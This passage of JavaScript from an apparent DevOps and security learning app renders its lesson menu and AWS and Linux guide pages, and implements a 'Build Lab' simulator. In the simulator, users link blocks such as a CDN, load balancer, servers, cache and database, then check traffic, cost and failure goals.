 {id:'ansible',kind:'lesson',lesson:'ansible',tag:'CONFIG',icon:'gear'},
 {id:'monitoring',kind:'lesson',lesson:'monitoring',tag:'Operations',icon:'clock'},
 {id:'observe',kind:'lesson',lesson:'observe',tag:'OBSERVABILITY',icon:'clock'},
 {id:'sre',kind:'lesson',lesson:'sre',tag:'RELIABILITY',icon:'shield'},
 {id:'iam',kind:'lesson',lesson:'iam',tag:'Security',icon:'lock'},
 {id:'devsecops',kind:'lesson',lesson:'devsecops',tag:'DEVSECOPS',icon:'lock'},
 {id:'labs',kind:'lesson',lesson:'labs',tag:'HANDS-ON',icon:'gear'},
 {id:'linux',kind:'lesson',lesson:'linux',tag:'Foundations',icon:'server'},
 {id:'files',kind:'lesson',lesson:'files',tag:'Foundations',icon:'folder'},
 {id:'fhs',kind:'lesson',lesson:'fhs',tag:'Foundations',icon:'folder'},
 {id:'perms',kind:'lesson',lesson:'perms',tag:'Security',icon:'lock'},
 {id:'accounts',kind:'lesson',lesson:'accounts',tag:'Foundations',icon:'user'},
 {id:'bash',kind:'lesson',lesson:'bash',tag:'BASH',icon:'server'},
 {id:'hardening',kind:'lesson',lesson:'hardening',tag:'HARDEN',icon:'shield'},
 {id:'tls',kind:'lesson',lesson:'tls',tag:'Security',icon:'lock'},
 {id:'logs',kind:'lesson',lesson:'logs',tag:'Security',icon:'firewall'},
 {id:'ir',kind:'lesson',lesson:'ir',tag:'Security',icon:'shield'},
 {id:'netsec',kind:'lesson',lesson:'netsec',tag:'NETWORK',icon:'server'},
 {id:'owasp',kind:'lesson',lesson:'owasp',tag:'WEB ATTACKS',icon:'shield'},
 {id:'attack',kind:'lesson',lesson:'attack',tag:'ATT&CK',icon:'shield'},
 {id:'lnx',kind:'lnx',name:'Linux guides',tag:'Foundations',icon:'server'},
 {id:'game',kind:'game',name:'Incident Room',tag:'Play',icon:'firewall'},
 {id:'lab',kind:'lab',name:'Build Lab',tag:'Practice',icon:'gear'},
 {id:'gp',kind:'gp',name:'Git Practice',tag:'Practice',icon:'commit'}
];
function lessonById(id){for(var i=0;i<LESSONS.length;i++)if(LESSONS[i].id===id)return LESSONS[i];return null}
function secName(s){return s.name||lessonById(s.lesson).name}
var MS='overview',MSVC=null,mLast=null;
function mCur(){if(gpOn)return 'gp';if(labOn)return 'lab';if(gameOn)return 'game';return (cur&&(cur.id==='ec2'||cur.id==='s3'))?'aws':(cur?cur.id:'overview')}
function mOpen(){mLast=document.activeElement;MS=mCur();MSVC=null;$('#mdl').hidden=false;try{document.body.style.overflow='hidden'}catch(e){}mRender();$('#mclose').focus()}
function mClose(){$('#mdl').hidden=true;try{document.body.style.overflow=''}catch(e){}if(mLast&&mLast.focus)mLast.focus()}
function secProg(s){
  if(s.kind==='game'||s.kind==='lab'||s.kind==='gp')return null;
  if(s.kind==='lnx')return [lnxSeen.length,LNX.length];
  if(s.kind==='lesson'){var L=lessonById(s.lesson);return [(seen[L.id]||[]).length,L.steps.length]}
  if(s.kind==='lnx')return [lnxSeen.length,LNX.length];
  var n=0,t=0;['ec2','s3'].forEach(function(id){var L=lessonById(id);n+=(seen[id]||[]).length;t+=L.steps.length});
  return [n+svcSeen.length,t+svcGuides().length];
}
function mCard(s){
  var pr=secProg(s),blurb,meta;
  if(s.kind==='lesson'){var L=lessonById(s.lesson);blurb=L.blurb;meta=L.steps.length+' steps'}
  else if(s.kind==='aws'){blurb='Hands-on EC2 and S3 lessons, plus short guides to '+svcGuides().length+' more AWS services.';meta='2 lessons · '+svcGuides().length+' guides'}
  else if(s.kind==='lnx'){blurb='Linux for DevOps and security: basics, commands, troubleshooting and hardening, as short guides with command tables.';meta=LNX.length+' guides'}
  else if(s.kind==='gp'){blurb='A practice repo you drive with real git commands. Watch the three areas and the commit graph change.';meta='6 missions'}
  else if(s.kind==='lab'){blurb='Design your own infrastructure, send traffic through it and see what it costs and where it breaks.';meta='5 goals'}
  else{blurb='An on-call game. Read the alert, pick your first move and beat the clock.';meta='Best '+lsGet('best',0)}
  return '<button class="scard" type="button" data-mgo="'+s.id+'"><span class="sh"><span class="sico">'+icSvg(s.icon,30)+'</span><span><span class="st">'+esc(s.tag)+'</span><span class="sn">'+esc(secName(s))+'</span></span></span><span class="sp">'+esc(blurb)+'</span><span class="smeta"><span>'+esc(meta)+'</span><span>'+(pr?pr[0]+'/'+pr[1]:'Play')+' →</span></span>'+(pr?'<span class="pb"><i style="width:'+Math.round(pr[0]/pr[1]*100)+'%"></i></span>':'')+'</button>';
}
function mSvcDetail(s){
  var rel=s[8]?lessonById(s[8]):null;
  return '<article class="svc"><div class="sh"><span class="sico">'+icSvg(s[3],40)+'</span><div><span class="st">AWS · '+esc(s[2])+'</span><h3 class="svt">'+esc(s[1])+'</h3></div></div><p class="lead">'+esc(s[4])+'</p>'+
   '<h4 class="mh4">Where DevOps uses it</h4><p>'+esc(s[5])+'</p>'+
   '<h4 class="mh4">Key ideas</h4><div class="tw"><table class="tb"><thead><tr><th>Term</th><th>Meaning</th></tr></thead><tbody>'+s[6].map(function(r){return '<tr><td><b>'+esc(r[0])+'</b></td><td>'+esc(r[1])+'</td></tr>'}).join('')+'</tbody></table></div>'+
   '<h4 class="mh4">Commands to know</h4><div class="tw"><table class="tb"><thead><tr><th>Command</th><th>What it does</th></tr></thead><tbody>'+s[7].map(function(r){return '<tr><td><code>'+esc(r[0])+'</code></td><td>'+esc(r[1])+'</td></tr>'}).join('')+'</tbody></table></div>'+
   '<p class="note">Commands need the AWS CLI and a configured profile. Never type access keys into a command. Use <code>aws configure</code> or a role. Replace placeholder values (ARN, ids, ACCOUNT) with your own.</p>'+
   '<div class="mnavrow"><button class="btn" type="button" data-mgo="aws">← All AWS services</button>'+(rel?'<button class="btn go" type="button" data-mlesson="'+rel.id+'"><span>Related lesson: '+esc(rel.name)+'</span><span aria-hidden="true">→</span></button>':'')+'</div></article>';
}
function mLnxDetail(s){
  var rel=lessonById('linux');
  return '<article class="svc"><div class="sh"><span class="sico">'+icSvg(s[3],40)+'</span><div><span class="st">Linux · '+esc(s[2])+'</span><h3 class="svt">'+esc(s[1])+'</h3></div></div><p class="lead">'+esc(s[4])+'</p>'+
   '<h4 class="mh4">When you need it</h4><p>'+esc(s[5])+'</p>'+
   '<h4 class="mh4">Key ideas</h4><div class="tw"><table class="tb"><thead><tr><th>Term</th><th>Meaning</th></tr></thead><tbody>'+s[6].map(function(r){return '<tr><td><b>'+esc(r[0])+'</b></td><td>'+esc(r[1])+'</td></tr>'}).join('')+'</tbody></table></div>'+
   '<h4 class="mh4">Commands to know</h4><div class="tw"><table class="tb"><thead><tr><th>Command</th><th>What it does</th></tr></thead><tbody>'+s[7].map(function(r){return '<tr><td><code>'+esc(r[0])+'</code></td><td>'+esc(r[1])+'</td></tr>'}).join('')+'</tbody></table></div>'+
   (s[8].length?'<h4 class="mh4">Common problems</h4><div class="tw"><table class="tb"><thead><tr><th>Symptom</th><th>Likely cause</th><th>What to do</th></tr></thead><tbody>'+s[8].map(function(r){return '<tr><td><b>'+esc(r[0])+'</b></td><td>'+esc(r[1])+'</td><td>'+esc(r[2])+'</td></tr>'}).join('')+'</tbody></table></div>':'')+
   '<p class="note">Try commands on a test VM first. Replace names, paths and addresses with your own. Never put passwords or keys in a command line, and take a backup before changing config files.</p>'+
   '<div class="mnavrow"><button class="btn" type="button" data-mgo="lnx">← All Linux guides</button><button class="btn go" type="button" data-mlesson="linux"><span>Related lesson: '+esc(rel.name)+'</span><span aria-hidden="true">→</span></button></div></article>';
}
function mRender(){
  var side='<div class="mh">'+icSvg('layers',26)+'<span>Overview</span></div><button class="mnav" type="button" data-mgo="overview"'+(MS==='overview'?' aria-current="true"':'')+'>'+icSvg('window',18)+'All sections</button>'+
   SECT.map(function(s){return '<button class="mnav" type="button" data-mgo="'+s.id+'"'+(MS===s.id?' aria-current="true"':'')+'>'+icSvg(s.icon,18)+esc(secName(s))+'</button>'}).join('');
  $('#mside').innerHTML=side;
  var title,sub,body='',s=null,i;
  for(i=0;i<SECT.length;i++)if(SECT[i].id===MS)s=SECT[i];
  if(MS==='overview'||!s){title='All sections';sub='Everything in OpsLens in one place. Pick a section on the left or a card below.';renderDash();body='<div class="kpis">'+$('#kpis').innerHTML+'</div><div class="sgrid">'+SECT.map(mCard).join('')+'</div><div class="bottom">'+$('#bottom').innerHTML+'</div>'}
  else if(s.kind==='lesson'){
    var L=lessonById(s.lesson),sv=seen[L.id]||[];
    title=L.name;sub=L.blurb;
    body='<ol class="msteps">'+L.steps.map(function(st,k){return '<li><button class="mstep" type="button" data-mstep="'+L.id+':'+k+'"><span class="mnum'+(sv.indexOf(k)>-1?' ok':'')+'">'+(sv.indexOf(k)>-1?'✓':(k+1))+'</span><span class="mtx"><b>'+esc(st.label)+'</b><span>'+esc(st.title)+'</span></span><span class="chipTag">'+esc(st.tag)+'</span></button></li>'}).join('')+'</ol>';
  }else if(s.kind==='gp'){
    title='Git Practice';sub='Type real git commands in a safe practice repo.';
    body='<div class="mgame"><p>Stage, commit, branch, merge, undo, stash and push. Six missions guide you, and a live commit graph shows what each command does.</p><button class="btn run" type="button" data-mgp="1">Open Git Practice</button></div>';
  }else if(s.kind==='lab'){
    title='Build Lab';sub='Design your own infrastructure and test it.';
    body='<div class="mgame"><p>Add blocks such as a CDN, load balancer, servers, cache and database. Link them, set the traffic level, and check your design against five goals.</p><button class="btn run" type="button" data-mlab="1">Open the Build Lab</button></div>';
  }else if(s.kind==='game'){
    title='Incident Room';sub='An on-call game. Read the alert, pick your first move and beat the clock.';
    body='<div class="mgame"><p>Best score <b>'+lsGet('best',0)+'</b> · Shifts played <b>'+lsGet('shifts',0)+'</b></p><button class="btn run" type="button" data-mgame="1">Open the Incident Room</button></div>';
  }else if(s.kind==='lnx'){
    if(MSVC){var lg=lnxById(MSVC);title=lg[1];sub='Linux guide';body=mLnxDetail(lg)}
    else{title='Linux for DevOps and security';sub='Basics, everyday commands, troubleshooting and hardening. Each guide has tables you can scan fast.';
      LNXCATS.forEach(function(c){var items=LNX.filter(function(x){return x[2]===c});if(!items.length)return;
        body+='<div class="agrp"><h4>'+esc(c)+'</h4><div class="sgrid compact">'+items.map(function(x){var rd=lnxSeen.indexOf(x[0])>-1;
          return '<button class="scard" type="button" data-mlnx="'+x[0]+'"><span class="sh"><span class="sico">'+icSvg(x[3],28)+'</span><span class="sn">'+esc(x[1])+'</span><span class="badge '+(rd?'rd':'gd')+'">'+(rd?'Read':'Guide')+'</span></span><span class="sp">'+esc(x[4])+'</span></button>'}).join('')+'</div></div>'})}
  }else if(MSVC){
    var sv2=svcById(MSVC);title=sv2[1];sub='AWS guide';body=mSvcDetail(sv2);
  }else{
    title='AWS for DevOps';sub='EC2 and S3 are full interactive lessons. The rest are short guides with the ideas and commands you need first.';
    AWSCATS.forEach(function(c){
      var items=SVC.filter(function(x){return x[2]===c});if(!items.length)return;
      body+='<div class="agrp"><h4>'+esc(c)+'</h4><div class="sgrid compact">'+items.map(function(x){
        var les=!x[7].length,at=les?'data-mlesson="'+x[8]+'"':'data-msvc="'+x[0]+'"',rd=!les&&svcSeen.indexOf(x[0])>-1;
        return '<button class="scard" type="button" '+at+'><span class="sh"><span class="sico">'+icSvg(x[3],28)+'</span><span class="sn">'+esc(x[1])+'</span><span class="badge '+(les?'les':(rd?'rd':'gd'))+'">'+(les?'Lesson':(rd?'Read':'Guide'))+'</span></span><span class="sp">'+esc(x[4])+'</span></button>';
      }).join('')+'</div></div>';
    });
  }
  $('#mtitle').textContent=title;$('#msub').textContent=sub;$('#mbody').innerHTML=body;$('#mbody').scrollTop=0;
}
document.addEventListener('click',function(e){
  var t=e.target;
  if(t.id==='mdl'){mClose();return}
  t=t.closest?t.closest('button'):null;if(!t)return;
  if(t.id==='menuBtn'){mOpen();return}
  if(t.id==='mclose'){mClose();return}
  if(t.dataset.mgo){MS=t.dataset.mgo;MSVC=null;mRender();return}
  if(t.dataset.msvc){MSVC=t.dataset.msvc;if(svcSeen.indexOf(MSVC)<0){svcSeen.push(MSVC);lsSet('svcseen',svcSeen)}mRender();return}
  if(t.dataset.mlnx){MS='lnx';MSVC=t.dataset.mlnx;if(lnxSeen.indexOf(MSVC)<0){lnxSeen.push(MSVC);lsSet('lnxseen',lnxSeen)}mRender();return}
  if(t.dataset.mstep){var p=t.dataset.mstep.split(':');mClose();pick(p[0],parseInt(p[1],10));return}
  if(t.dataset.mlesson){mClose();pick(t.dataset.mlesson,0);return}
  if(t.dataset.mgame){mClose();showGame();return}
  if(t.dataset.mlab){mClose();showLab();return}
  if(t.dataset.mgp){mClose();showGP();return}
});
document.addEventListener('keydown',function(e){
  if($('#mdl').hidden)return;
  if(e.key==='Escape'){e.stopPropagation();mClose();return}
  if(e.key==='Tab'){
    var f=[].slice.call($('#mdl').querySelectorAll('button')).filter(function(b){return b.offsetParent!==null});
    if(!f.length)return;var a=f[0],z=f[f.length-1];
    if(e.shiftKey&&document.activeElement===a){e.preventDefault();z.focus()}
    else if(!e.shiftKey&&document.activeElement===z){e.preventDefault();a.focus()}
  }
},true);

/* ---------- Build Lab: design your own infrastructure and test it ---------- */
var labOn=false,LAB=null,labSel=null,labMode=false,labFrom=null,labDemand=300,labBuilt=false,labClr=0,labDrag=null;
var LT={
 users:{name:'Users',icon:'user',cost:0,hint:'People sending requests. Always present.'},
 cdn:{name:'CDN',icon:'globe',cost:0.01,hint:'CloudFront. Serves about 60% of requests from cache.'},
 fw:{name:'Firewall',icon:'firewall',cost:0,hint:'Security group or WAF. Only lets wanted traffic in.'},
 lb:{name:'Load balancer',icon:'lb',cost:0.03,hint:'ALB. Spreads traffic over healthy servers, up to 1000 req/s.'},
 server:{name:'Server',icon:'server',cost:0.04,hint:'EC2 or containers. Each instance handles 60 req/s.'},
 cache:{name:'Cache',icon:'flask',cost:0.05,hint:'ElastiCache. Answers about 70% of reads, so the database sees 30%.'},
 db:{name:'Database',icon:'db',cost:0.07,hint:'RDS. Handles 200 req/s. Multi-AZ adds a standby copy.'},
 store:{name:'Storage',icon:'bucket',cost:0.01,hint:'S3. Holds static files such as images and scripts.'}
};
var LCOL={users:60,cdn:190,fw:320,lb:450,server:580,cache:710,db:830,store:710};
function labStarter(){return {seq:3,nodes:[{id:'n1',t:'users',x:60,y:220},{id:'n2',t:'server',x:580,y:220,n:1}],links:[['n1','n2']]}}
function labExample(){return {seq:10,nodes:[
 {id:'n1',t:'users',x:60,y:220},{id:'n2',t:'cdn',x:190,y:220},{id:'n3',t:'fw',x:320,y:220},{id:'n4',t:'lb',x:450,y:220},
 {id:'n5',t:'server',x:580,y:220,n:3},{id:'n6',t:'cache',x:710,y:150},{id:'n7',t:'db',x:830,y:220,ha:true},{id:'n8',t:'store',x:710,y:330}],
 links:[['n1','n2'],['n2','n3'],['n2','n8'],['n3','n4'],['n4','n5'],['n5','n6'],['n6','n7'],['n5','n7']]}}
function labLoad(){var d=lsGet('lab',null);if(d&&d.nodes&&d.links&&d.nodes.length)return d;return labStarter()}
function labSave(){lsSet('lab',LAB)}
function labNode(id){for(var i=0;i<LAB.nodes.length;i++)if(LAB.nodes[i].id===id)return LAB.nodes[i];return null}
function labMsg(t){var m=$('#lmsg');if(m)m.textContent=t||''}
function labAdd(t){
  if(LAB.nodes.length>=14){labMsg('That is the maximum of 14 blocks.');return}
  var x=LCOL[t],y=t==='store'?330:80,k,tries=0;
  function busy(yy){return LAB.nodes.some(function(n){return Math.abs(n.x-x)<110&&Math.abs(n.y-yy)<80})}
  while(busy(y)&&tries<8){y+=90;if(y>380)y=80;tries++}
  var n={id:'n'+(++LAB.seq),t:t,x:x,y:y};if(t==='server')n.n=1;if(t==='db')n.ha=false;
  LAB.nodes.push(n);labSel={k:'n',id:n.id};labMsg('Added '+LT[t].name+'. Click Link, then two blocks, to connect them.');labSave();labRender();
}
function labDel(){
  if(!labSel)return;
  if(labSel.k==='l'){LAB.links.splice(labSel.i,1)}
  else{var n=labNode(labSel.id);if(!n||n.t==='users'){labMsg('The Users block stays.');return}
    LAB.nodes=LAB.nodes.filter(function(x){return x.id!==n.id});LAB.links=LAB.links.filter(function(l){return l[0]!==n.id&&l[1]!==n.id})}
  labSel=null;labSave();labRender();
}
function labTryLink(a,b){
  if(a===b)return;var A=labNode(a),B=labNode(b);
  if(B.t==='users'){labMsg('Nothing sends traffic into Users.');return}
  if(LAB.links.some(function(l){return (l[0]===a&&l[1]===b)||(l[0]===b&&l[1]===a)})){labMsg('Those two are already linked.');return}
  LAB.links.push([a,b]);labMsg('Linked '+LT[A.t].name+' to '+LT[B.t].name+'.');labSave();
}
/* the simplified traffic model */
function labEval(D,chaos){
  var N={},out={},i;
  LAB.nodes.forEach(function(n){N[n.id]=n;out[n.id]=[]});
  LAB.links.forEach(function(l){if(N[l[0]]&&N[l[1]])out[l[0]].push(l[1])});
  function cnt(n){if(n.dead)return 0;var c=n.n||1;if(chaos===n.id)c-=1;return Math.max(0,c)}
  function isUp(n){if(n.t==='server')return cnt(n)>0;if(n.dead)return false;if(chaos===n.id&&!(n.t==='db'&&n.ha))return false;return true}
  function up(id){return isUp(N[id])}
  var inF={},lk={},srv={},cdnAbs=0,dbLoad=0;
  function fan(id,list,f,d){if(!list.length)return;var s=f/list.length;list.forEach(function(x){var k=id+'>'+x;lk[k]=(lk[k]||0)+s;push(x,s,d+1)})}
  function push(id,f,d){
    if(f<0.001||d>9)return;var n=N[id];inF[id]=(inF[id]||0)+f;if(!isUp(n))return;
    var outs=out[id].filter(function(x){return N[x].t!=='store'}),al=outs.filter(up);
    if(n.t==='fw')fan(id,al,f,d);
    else if(n.t==='cdn'){cdnAbs+=f*0.6;fan(id,al,f*0.4,d)}
    else if(n.t==='lb')fan(id,al,Math.min(f,1000),d);
    else if(n.t==='cache')fan(id,al.filter(function(x){return N[x].t==='db'}),f*0.3,d);
    else if(n.t==='db')dbLoad+=f;
    else if(n.t==='server'){
      var h=Math.min(f,60*cnt(n)),caches=al.filter(function(x){return N[x].t==='cache'}),dbs=al.filter(function(x){return N[x].t==='db'});
      var allDb=outs.filter(function(x){return N[x].t==='db'}),allC=outs.filter(function(x){return N[x].t==='cache'});
      var cdb=function(c){return out[c].filter(function(x){return N[x].t==='db'})};
      var needs=allDb.length>0||allC.some(function(c){return cdb(c).length>0});
      var has=dbs.length>0||caches.some(function(c){return cdb(c).some(up)});
      srv[id]={h:h,needs:needs,ok:!needs||has};
      if(srv[id].ok){if(caches.length)fan(id,caches,h,d);else if(dbs.length)fan(id,dbs,h,d)}
    }
  }
  var U=null;LAB.nodes.forEach(function(n){if(n.t==='users')U=n});
  if(U){var uo=out[U.id];if(uo.length){var s=D/uo.length;uo.forEach(function(x){lk[U.id+'>'+x]=(lk[U.id+'>'+x]||0)+s;push(x,s,1)})}}
  var dbUp=LAB.nodes.filter(function(n){return n.t==='db'&&isUp(n)}).length,dbCap=200*dbUp,f=dbLoad>0?Math.min(1,dbCap/Math.max(dbLoad,0.001)):1;
  var served=cdnAbs;
  Object.keys(srv).forEach(function(id){var q=srv[id];if(q.ok)served+=q.h*(q.needs?f:1)});
  served=Math.min(served,D);
  return {D:D,served:served,pct:D>0?served/D:0,inF:inF,lk:lk,f:f,dbCap:dbCap,dbLoad:dbLoad,cnt:cnt,up:isUp,N:N,out:out};
}
function labCost(){
  var c=0;LAB.nodes.forEach(function(n){var d=LT[n.t].cost;if(n.t==='server')c+=d*(n.n||1);else if(n.t==='db')c+=d*(n.ha?2:1);else c+=d});return c;
}
function labGoals(r){
  var N=r.N,out=r.out,U=null,g=[],i;
  LAB.nodes.forEach(function(n){if(n.t==='users')U=n});
  /* 1 traffic */
  g.push([r.pct>=0.95,'Handle the traffic','Serve at least 95% of '+r.D+' req/s. Now: '+Math.round(r.pct*100)+'%.','Add servers, put a load balancer in front, or add a CDN so fewer requests reach the servers.']);
  /* 2 survive one failure */
  var worst=1,wn=null;
  LAB.nodes.forEach(function(n){if(n.t==='server'||n.t==='db'||n.t==='cache'){var q=labEval(r.D,n.id).pct;if(q<worst){worst=q;wn=n}}});
  var ok2=r.pct>=0.95&&worst>=0.85&&LAB.nodes.some(function(n){return n.t==='server'});
  var h2=!wn?(r.pct<0.95?'Fix the traffic goal first.':'Survives every single failure.'):'If the '+LT[wn.t].name.toLowerCase()+' fails, only '+Math.round(worst*100)+'% is served. '+(wn.t==='server'?'Add a second instance.':wn.t==='db'?'Turn on Multi-AZ.':'Link servers straight to the database as well, so they can bypass a failed cache.');
  g.push([ok2,'Survive one failure','Lose any one server, cache or database and still serve 85% or more.',ok2?'Every single failure is covered.':h2]);
  /* 3 front door */
  var uo=U?out[U.id]:[],front=uo.length>0&&uo.every(function(x){var t=N[x].t;return t==='cdn'||t==='fw'||t==='lb'});
  var seenF={},q=uo.slice(),fwr=false;while(q.length){var id=q.shift();if(seenF[id])continue;seenF[id]=1;if(N[id].t==='fw')fwr=true;out[id].forEach(function(x){q.push(x)})}
  g.push([front&&fwr,'Protect the front door','Users reach only a CDN, firewall or load balancer, and a firewall sits on the path.',front?'Add a Firewall and link it on the path from Users.':'Do not link Users straight to servers or the database. Put a CDN, firewall or load balancer in front.']);
  /* 4 cache */
  var c4=LAB.nodes.some(function(n){return n.t==='cache'&&LAB.links.some(function(l){return l[1]===n.id&&N[l[0]].t==='server'})&&out[n.id].some(function(x){return N[x].t==='db'})});
  g.push([c4,'Cache protects the database','A server links to a cache and the cache links to the database.','Add a Cache, link a Server to it, then link the Cache to the Database.']);
  /* 5 static */
  var c5=LAB.nodes.some(function(n){return n.t==='store'&&LAB.links.some(function(l){return l[1]===n.id&&(N[l[0]].t==='cdn'||N[l[0]].t==='server')})});
  g.push([c5,'Static files off the servers','Storage is linked from a CDN or a server.','Add Storage, then link a CDN to it so images and scripts come from S3.']);
  return g;
}
function labPath(a,b){
  var sx=a.x+(b.x>=a.x?48:-48),ex=b.x+(b.x>=a.x?-48:48),dx=Math.max(30,Math.abs(ex-sx)/2)*(b.x>=a.x?1:-1);
  return 'M'+sx+','+a.y+' C'+(sx+dx)+','+a.y+' '+(ex-dx)+','+b.y+' '+ex+','+b.y;
}
function labDraw(r){
  var s='<defs><marker id="larr" viewBox="0 0 10 10" refX="8" refY="5" markerWidth="7" markerHeight="7" orient="auto"><path d="M0,0 L10,5 L0,10 Z" fill="#ff8a1f"/></marker></defs>';
  s+='<rect x="0" y="0" width="900" height="440" fill="none" data-lbg="1"/>';
  LAB.links.forEach(function(l,i){
    var a=labNode(l[0]),b=labNode(l[1]);if(!a||!b)return;
    var d=labPath(a,b),f=r.lk[l[0]+'>'+l[1]]||0,dead=!r.up(r.N[l[1]]),sel=labSel&&labSel.k==='l'&&labSel.i===i;
    s+='<path d="'+d+'" fill="none" stroke="'+(sel?'#f2c744':(dead?'#ff5f6d':'#ff8a1f'))+'" stroke-opacity="'+(f>0||sel?.85:.35)+'" stroke-width="'+(sel?3.4:1.4+Math.min(3,f/150))+'"'+(dead?' stroke-dasharray="5 5"':'')+' marker-end="url(#larr)"/>';
    var np=Math.min(3,Math.ceil(f/90));for(var k=0;k<np;k++)s+=packet(d,2.4,k*(2.4/np),'req');
    s+='<path d="'+d+'" fill="none" stroke="transparent" stroke-width="16" data-llink="'+i+'" style="cursor:pointer"/>';
  });
  LAB.nodes.forEach(function(n){
    var T0=LT[n.t],up=r.up(n),inn=r.inF[n.id]||0,util=0,sub='';
    if(n.t==='server'){var c=r.cnt(n);util=c?inn/(60*c):(inn>0?2:0);sub='×'+(n.n||1)+(c?' · '+Math.round(Math.min(util,9.99)*100)+'%':' · down')}
    else if(n.t==='lb'){util=inn/1000;sub=Math.round(inn)+' req/s'}
    else if(n.t==='db'){util=r.dbCap?r.dbLoad/r.dbCap:0;sub=(n.ha?'HA · ':'')+Math.round(r.dbLoad)+' req/s'}
    else if(n.t==='users'){sub=r.D+' req/s'}
    else if(n.t==='cdn'){sub=Math.round(inn)+' in'}
    else sub=Math.round(inn)+' in';
    var col=!up?'#ff5f6d':(util>=1?'#ff5f6d':(util>0.8?'#ffa24a':'#ff8a1f')),sel=labSel&&labSel.k==='n'&&labSel.id===n.id,pick=labFrom===n.id;
    s+='<g class="lnode" data-lnode="'+n.id+'" transform="translate('+(n.x-48)+','+(n.y-36)+')"><rect width="96" height="72" rx="12" fill="'+(ISOK.node==='#ffffff'?'#ffffff':'rgba(8,18,26,.94)')+'" stroke="'+(pick?'#f2c744':col)+'" stroke-width="'+(sel||pick?2.6:1.4)+'"'+(sel?' stroke-dasharray="6 4"':'')+' style="filter:drop-shadow(0 0 6px '+col+'55)"/>'+
      ic(n.t==='users'?'user':T0.icon,34,4,28,{})+T(48,46,T0.name,'lbl xs','middle')+T(48,62,sub,'lbl sm','middle')+
      (up?'':'<path d="M32,12 l32,32 m0,-32 l-32,32" class="cross"/>')+'</g>';
  });
  return s;
}
function labRender(){
  if(!labBuilt)return;
  var r=labEval(labDemand,null),gl=labGoals(r),met=gl.filter(function(x){return x[0]}).length,cost=labCost();
  $('#lsvg').innerHTML=labDraw(r);
  $('#lmetrics').innerHTML='<div class="tile"><div class="k">Traffic</div><div class="v">'+labDemand+' req/s</div></div><div class="tile '+(r.pct>=0.95?'ok':(r.pct>=0.6?'warn':'bad'))+'"><div class="k">Served</div><div class="v">'+Math.round(r.pct*100)+'%</div></div><div class="tile"><div class="k">Cost (est.)</div><div class="v">$'+cost.toFixed(2)+'/hr</div></div><div class="tile '+(met===5?'ok':'')+'"><div class="k">Goals</div><div class="v">'+met+' / 5</div></div>';
  $('#lgoals').innerHTML='<h3 class="ph">Goals <small>'+met+' of 5 met</small></h3><ul class="lgoals">'+gl.map(function(g){return '<li class="'+(g[0]?'done':'')+'"><span class="lck">'+(g[0]?'✓':'○')+'</span><span><b>'+esc(g[1])+'</b><small>'+esc(g[0]?g[2]:g[3])+'</small></span></li>'}).join('')+'</ul><p class="lnote">Cost is an illustrative estimate (about $'+(cost*730).toFixed(0)+' a month). Real AWS prices differ by region, so check the pricing page. This is a simplified model for practice.</p>';
  var ins='<h3 class="ph">Selected block</h3>';
  if(labSel&&labSel.k==='l'){ins+='<p>A link is selected.</p><div class="lrow"><button class="btn" type="button" data-ldel="1">Delete link</button></div>'}
  else if(labSel&&labNode(labSel.id)){
    var n=labNode(labSel.id),T0=LT[n.t];
    ins+='<p><b>'+esc(T0.name)+'</b><br>'+esc(T0.hint)+'</p><div class="lrow">';
    if(n.t==='server')ins+='<button class="btn" type="button" data-lstep="-1" aria-label="Fewer instances">−</button><span class="lval">'+(n.n||1)+' instance'+((n.n||1)>1?'s':'')+'</span><button class="btn" type="button" data-lstep="1" aria-label="More instances">+</button>';
    if(n.t==='db')ins+='<label class="lchk"><input type="checkbox" id="lha"'+(n.ha?' checked':'')+'> Multi-AZ standby</label>';
    if(n.t!=='users'){ins+='<button class="btn" type="button" data-lkill="1">'+(n.dead?'Bring it back':'Simulate failure')+'</button><button class="btn" type="button" data-ldel="1">Delete</button>'}
    ins+='</div>';
  }else ins+='<p class="lnote">Click a block to edit it. Drag blocks to move them.</p>';
  $('#linspect').innerHTML=ins;
  var mb=$('#lmode');if(mb){mb.setAttribute('aria-pressed',labMode?'true':'false');mb.textContent=labMode?(labFrom?'Now click the target block':'Click the first block'):'Link blocks'}
}
function labBuild(){
  labBuilt=true;
  $('#lab').innerHTML='<div class="labhead"><h2>Build Lab</h2><p>Design your own infrastructure. Add blocks, link them, then send traffic through the design and see what it can handle, what it costs and where it breaks.</p></div>'+
   '<div class="labbar"><div class="lpal" role="group" aria-label="Add a block">'+['cdn','fw','lb','server','cache','db','store'].map(function(t){return '<button class="btn lpb" type="button" data-ladd="'+t+'" title="'+esc(LT[t].hint)+'">'+icSvg(LT[t].icon,20)+esc(LT[t].name)+'</button>'}).join('')+'</div>'+
   '<div class="lpal"><button class="btn run" type="button" id="lmode" aria-pressed="false">Link blocks</button>'+
   '<label class="ltraf">Traffic <input type="range" id="lDemand" min="50" max="1000" step="50" value="'+labDemand+'"><output id="lDemandV">'+labDemand+' req/s</output></label></div></div>'+
   '<div class="labgrid"><div class="labcanvas"><svg id="lsvg" viewBox="0 0 900 440" role="img" aria-label="Your infrastructure design"></svg><p class="lmsg" id="lmsg" aria-live="polite"></p></div>'+
   '<div class="labside"><div class="metrics" id="lmetrics"></div><section class="panel" id="lgoals"></section><section class="panel" id="linspect"></section>'+
   '<div class="lrow"><button class="btn" type="button" data-lex="example">Load a solved example</button><button class="btn" type="button" data-lex="start">Start over</button></div></div></div>';
}
function showLab(fromH){
  clearTimers();hideGame();labOn=true;$('.app').classList.add('lb');
  if(!LAB)LAB=labLoad();if(!labBuilt)labBuild();
  renderStatic();labRender();
  if(!fromH){try{history.replaceState(null,'','#lab')}catch(e){location.hash='lab'}}
  try{window.scrollTo(0,0)}catch(e){}
}
function hideLab(){hideGP();if(!labOn)return;labOn=false;labMode=false;labFrom=null;$('.app').classList.remove('lb')}
function labPt(e){var sv=$('#lsvg'),m=sv.getScreenCTM();if(!m)return [0,0];var p=sv.createSVGPoint();p.x=e.clientX;p.y=e.clientY;p=p.matrixTransform(m.inverse());return [p.x,p.y]}
document.addEventListener('pointerdown',function(e){
  if(!labOn||!e.target.closest)return;
  var g=e.target.closest('[data-lnode]');
  if(g){var n=labNode(g.getAttribute('data-lnode')),p=labPt(e);labDrag={id:n.id,dx:n.x-p[0],dy:n.y-p[1],sx:e.clientX,sy:e.clientY,moved:false};e.preventDefault();return}
  var lk=e.target.closest('[data-llink]');
  if(lk){labSel={k:'l',i:parseInt(lk.getAttribute('data-llink'),10)};labFrom=null;labRender();return}
  if(e.target.closest('#lsvg')){labSel=null;if(labMode)labFrom=null;labRender()}
});
document.addEventListener('pointermove',function(e){
  if(!labDrag)return;
